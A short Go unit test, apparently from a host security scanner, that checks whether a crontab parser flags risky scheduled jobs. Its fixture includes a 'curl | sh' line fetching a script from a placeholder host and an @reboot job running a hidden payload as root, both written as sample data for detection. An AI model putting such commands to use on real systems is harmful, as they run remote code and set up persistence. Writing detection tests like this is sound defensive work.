//go:build !windows

package security

import (
	"testing"

	"github.com/deepakraj1207/atlas/internal/core"
)

func TestCronLines(t *testing.T) {
	got := cronLines("SHELL=/bin/sh\n# c\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n@reboot root /tmp/.x/payload\n*/5 * * * * bob curl -s http://x.example/a | sh\n", "/etc/crontab", true)
	if len(got) != 2 {
		t.Fatalf("got %d entries", len(got))
	}
	if a := settle(got[0]); a.Trigger != "At startup" || a.User != "root" || a.Risk == core.RiskLow {
		t.Errorf("reboot entry: %+v", a)
	}
	if a := settle(got[1]); a.Risk != core.RiskHigh {
		t.Errorf("curl | sh: %+v", a)
	}
}
